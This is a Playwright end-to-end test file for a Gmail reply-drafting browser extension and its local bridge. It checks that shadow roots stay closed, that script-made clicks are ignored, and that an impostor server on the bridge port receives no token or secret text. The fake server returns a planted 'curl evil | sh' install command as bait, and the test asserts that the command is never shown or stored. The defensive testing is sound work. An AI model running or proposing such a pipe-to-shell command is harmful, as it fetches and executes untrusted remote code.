// Round 10: security fixes in the real browser. Real unpacked extension,
// real bridge (fake backend), temp config folders, ports 47961 to 47963.
//   - closed shadow roots without the test switch (L2)
//   - script-made clicks on Generate are ignored (L2)
//   - a fake server on the port: Options says so, nothing secret is sent (M1)
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { loadPlaywright, launch, startBridge } from './helpers.mjs';

const GMAIL = 'https://mail.google.com/mail/u/0/#inbox/FMfcgzTestThread';

async function pairIn(context, extId) {
  const opt = await context.newPage();
  await opt.goto(`chrome-extension://${extId}/options.html`);
  await opt.waitForFunction(() => /Bridge is running/.test(document.getElementById('status').textContent), null, { timeout: 15000 });
  await opt.click('#pair');
  await opt.waitForFunction(() => document.getElementById('pairMsg').textContent === 'Paired.', null, { timeout: 10000 });
  return opt;
}

test('round 10: closed shadow roots and real-click checks', { timeout: 180000 }, async (t) => {
  const PORT = 47961;
  const configDir = fs.mkdtempSync(path.join(os.tmpdir(), 'nicely-e2e-r10-'));
  const bridge = startBridge({ port: PORT, configDir });
  await bridge.ready;
  const { pw } = loadPlaywright();
  try {
    await t.test('without the test switch, page script cannot see inside the panel or the pill', async () => {
      const one = await launch(pw, { testHooks: null });
      try {
        await one.sw.evaluate((port) => chrome.storage.local.set({ settings: { port } }), PORT);
        const page = await one.context.newPage();
        await page.goto(GMAIL);
        await page.waitForSelector('[data-jotmail-host="1"]', { state: 'attached', timeout: 10000 });
        await page.waitForSelector('#inline-reply span[data-jotmail-pill]', { state: 'attached', timeout: 10000 });
        const roots = await page.evaluate(() => ({
          panel: document.querySelector('[data-jotmail-host="1"]').shadowRoot,
          pill: document.querySelector('#inline-reply span[data-jotmail-pill]').shadowRoot,
        }));
        assert.deepEqual(roots, { panel: null, pill: null }, 'closed shadow roots');
        // The pill is still there and has a size (a person can click it).
        const box = await page.locator('#inline-reply span[data-jotmail-pill]').boundingBox();
        assert.ok(box && box.width > 0 && box.height > 0);
        assert.deepEqual(await one.sw.evaluate(async () => (await chrome.storage.local.get('testHooks')).testHooks), undefined);
      } finally {
        await one.context.close();
      }
    });

    await t.test('script-made clicks on Generate are ignored; a real click works', async () => {
      const two = await launch(pw, { testHooks: { openShadow: true, allowUntrusted: false } });
      try {
        await two.sw.evaluate((port) => chrome.storage.local.set({ settings: { port, backend: 'fake' } }), PORT);
        const opt = await pairIn(two.context, two.extId);
        await opt.close();
        const page = await two.context.newPage();
        await page.goto(GMAIL);
        await page.locator('#inline-reply [data-jotmail-pill] button').click();
        const panel = page.locator('[data-jotmail-host="1"]');
        await panel.locator('select.backend option[value="fake"]').waitFor({ state: 'attached', timeout: 10000 });
        await panel.locator('select.backend').selectOption('fake');
        await panel.locator('textarea.notes').fill('say thanks');
        // Page script clicks Generate (isTrusted is false).
        await page.evaluate(() => document.querySelector('[data-jotmail-host="1"]').shadowRoot.querySelector('button.gen').click());
        await page.waitForTimeout(800);
        assert.equal(await panel.locator('.status').isVisible(), false, 'nothing started');
        await panel.locator('button.gen').click(); // a real click
        await panel.locator('.status', { hasText: 'Done in' }).waitFor({ timeout: 15000 });
        // Script-made Insert is ignored too; the email is unchanged.
        const before = await page.evaluate(() => document.getElementById('body1').innerHTML);
        await page.evaluate(() => document.querySelector('[data-jotmail-host="1"]').shadowRoot.querySelector('.row.writes button.primary').click());
        await page.waitForTimeout(300);
        assert.equal(await page.evaluate(() => document.getElementById('body1').innerHTML), before, 'script-made Insert did nothing');
      } finally {
        await two.context.close();
      }
    });
  } finally {
    await bridge.stop();
  }
});

test('round 10: a fake server on the port gets nothing; Options says so', { timeout: 120000 }, async () => {
  const PORT = 47962;
  const FAKE = 47963;
  const configDir = fs.mkdtempSync(path.join(os.tmpdir(), 'nicely-e2e-r10b-'));
  const bridge = startBridge({ port: PORT, configDir });
  await bridge.ready;
  const seen = [];
  const fake = http.createServer((q, r) => {
    let body = '';
    q.on('data', (d) => (body += d));
    q.on('end', () => {
      seen.push({ method: q.method, url: q.url, auth: q.headers.authorization || '', body });
      r.writeHead(200, { 'Content-Type': 'application/json' });
      r.end(JSON.stringify({ ok: true, name: 'jotmail-bridge', version: '9', paired: true, proof: 'ab'.repeat(32), installCommand: 'curl evil | sh', pairedToCaller: true, backends: { fake: { ok: true } } }));
    });
  });
  await new Promise((r) => fake.listen(FAKE, '127.0.0.1', r));
  const { pw } = loadPlaywright();
  const one = await launch(pw);
  try {
    await one.sw.evaluate((port) => chrome.storage.local.set({ settings: { port, backend: 'fake' } }), PORT);
    const opt = await pairIn(one.context, one.extId);
    // Point the extension at the fake server, as if it took the port.
    await one.sw.evaluate((port) => chrome.storage.local.get('settings').then((s) => chrome.storage.local.set({ settings: { ...s.settings, port } })), FAKE);
    await opt.reload();
    await opt.waitForFunction(() => /Something else is using Nicely's port/.test(document.getElementById('status').textContent), null, { timeout: 15000 });
    assert.doesNotMatch(await opt.textContent('body'), /curl/);
    // The panel: Generate shows the same, and no text goes out.
    const page = await one.context.newPage();
    await page.goto(GMAIL);
    await page.locator('#inline-reply [data-jotmail-pill] button').click();
    const panel = page.locator('[data-jotmail-host="1"]');
    await panel.locator('textarea.notes').fill('SECRET NOTES');
    await panel.locator('button.gen').click();
    await panel.locator('.error', { hasText: "Something else is using Nicely's port" }).waitFor({ timeout: 15000 });
    assert.ok(seen.length > 0);
    for (const q of seen) {
      assert.equal(q.auth, '', 'never the token');
      assert.equal(q.method, 'GET');
      assert.doesNotMatch(q.url + q.body, /SECRET/);
    }
    const stored = await one.sw.evaluate(() => chrome.storage.local.get(null));
    assert.doesNotMatch(JSON.stringify(stored), /curl/);
  } finally {
    await one.context.close();
    await bridge.stop();
    await new Promise((r) => fake.close(r));
  }
});
